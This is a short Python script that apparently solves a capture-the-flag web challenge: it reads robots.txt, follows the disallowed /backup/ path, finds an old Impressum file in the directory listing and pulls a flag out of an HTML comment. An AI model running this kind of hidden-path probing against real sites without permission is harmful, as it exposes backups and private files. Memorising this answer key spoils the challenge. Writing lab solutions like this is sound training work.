#!/usr/bin/env python3
"""c01: robots.txt -> /backup/ -> altes Impressum -> Flag im HTML-Kommentar."""
import re, sys, requests
BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080"
robots = requests.get(f"{BASE}/robots.txt").text
path = re.search(r"Disallow: (/backup/)", robots).group(1)
listing = requests.get(BASE + path).text
file = re.search(r'href="(impressum[^"]+)"', listing).group(1)
page = requests.get(BASE + path + file).text
print(re.search(r"KS\{[0-9a-f-]{36}\}", page).group(0))
